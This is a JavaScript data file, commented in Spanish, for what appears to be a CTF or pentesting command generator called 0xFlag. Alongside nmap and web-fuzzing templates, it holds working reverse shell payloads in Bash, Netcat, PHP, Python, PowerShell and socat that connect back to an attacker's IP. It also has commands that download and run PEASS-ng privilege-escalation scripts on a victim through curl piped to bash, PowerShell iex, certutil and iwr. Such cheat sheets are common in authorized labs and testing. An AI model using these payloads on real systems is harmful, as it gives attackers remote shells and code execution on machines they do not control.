/* ============================================================================
 * 0xFlag · Diccionario de comandos
 * ----------------------------------------------------------------------------
 * Todo lo que genera la herramienta sale de aquí. Para añadir o cambiar un
 * comando, edita el objeto que toque y recarga la página: no hace falta nada
 * más (ni servidor, ni compilar).
 *
 * Marcadores que se sustituyen al vuelo:
 *   {ip}        IP objetivo (RHOST) o, en reverse shells/PEASS, tu IP (LHOST)
 *   {port}      puerto
 *   {url}       URL objetivo
 *   {wordlist}  diccionario
 * ========================================================================== */

// --- Nmap: cada escaneo guarda la salida en un .txt con -oN -------------------
window.nmapDataDB = {
  ping:    "nmap -sn {ip} -oN scan_hosts.txt",
  fast:    "nmap -F {ip} -oN scan_fast.txt",
  top:     "nmap -sV -sC --top-ports 1000 {ip} -oN scan_top.txt",
  full:    "nmap -p- -sV -sC {ip} -oN scan_full.txt",
  stealth: "nmap -sS -p- {ip} -oN scan_stealth.txt",
  udp:     "nmap -sU --top-ports 100 {ip} -oN scan_udp.txt",
  vuln:    "nmap -sV --script vuln {ip} -oN scan_vuln.txt"
};

// --- Discovery / fuzzing web --------------------------------------------------
// Las extensiones se añaden en app.js con la opción correcta de cada herramienta.
window.discoveryToolsDB = {
  gobuster:  "gobuster dir -u {url} -w {wordlist} {extensions}",
  ffuf:      "ffuf -u {url} -w {wordlist} {extensions}",
  dirsearch: "dirsearch -u {url} -w {wordlist} {extensions}"
};

// --- Reverse shells -----------------------------------------------------------
// payload: lo que se ejecuta en la víctima. listener: lo que escuchas tú
// (por defecto 'nc -lvnp {port}'; indícalo solo si cambia, como en socat).
window.reverseShellsDB = {
  bash:       { label: "Bash",       payload: "bash -i >& /dev/tcp/{ip}/{port} 0>&1" },
  nc:         { label: "Netcat",     payload: "rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f" },
  nc_e:       { label: "Netcat -e",  payload: "nc -e /bin/sh {ip} {port}" },
  php:        { label: "PHP",        payload: "php -r '$sock=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'" },
  python:     { label: "Python3",    payload: "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'" },
  powershell: (() => {
    // Script interno (sin el envoltorio `powershell -nop -c "..."`): se reutiliza
    // para generar el comando -EncodedCommand (Base64 UTF-16LE) en app.js.
    const ps = "$c=New-Object System.Net.Sockets.TCPClient('{ip}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($s2);$s.Write($sb,0,$sb.Length);$s.Flush()}";
    return { label: "PowerShell", payload: 'powershell -nop -c "' + ps + '"', psScript: ps };
  })(),
  socat:      { label: "Socat",      payload: "socat tcp-connect:{ip}:{port} exec:/bin/bash,pty,stderr,setsid,sigint,sane", listener: "socat file:`tty`,raw,echo=0 tcp-listen:{port}" }
};

// --- PEASS-ng: servidor en tu máquina + descarga/ejecución en la víctima ------
window.peassDB = {
  linpeas: {
    label: "Linux (linpeas.sh)",
    server: "python3 -m http.server {port}",
    exec: [
      { label: "curl (en memoria)", cmd: "curl -s http://{ip}:{port}/linpeas.sh | bash" },
      { label: "wget (en memoria)", cmd: "wget -qO- http://{ip}:{port}/linpeas.sh | bash" },
      { label: "Descargar a /tmp",  cmd: "wget http://{ip}:{port}/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh && /tmp/linpeas.sh" }
    ]
  },
  winpeas: {
    label: "Windows (winPEAS)",
    server: "python3 -m http.server {port}",
    exec: [
      { label: "PowerShell (.ps1 en memoria)", cmd: "powershell -c \"iex (New-Object Net.WebClient).DownloadString('http://{ip}:{port}/winPEAS.ps1')\"" },
      { label: "certutil (.exe)",              cmd: "certutil -urlcache -f http://{ip}:{port}/winPEASx64.exe winpeas.exe && winpeas.exe" },
      { label: "iwr (.exe)",                   cmd: "iwr http://{ip}:{port}/winPEASx64.exe -OutFile winpeas.exe; .\\winpeas.exe" }
    ]
  }
};
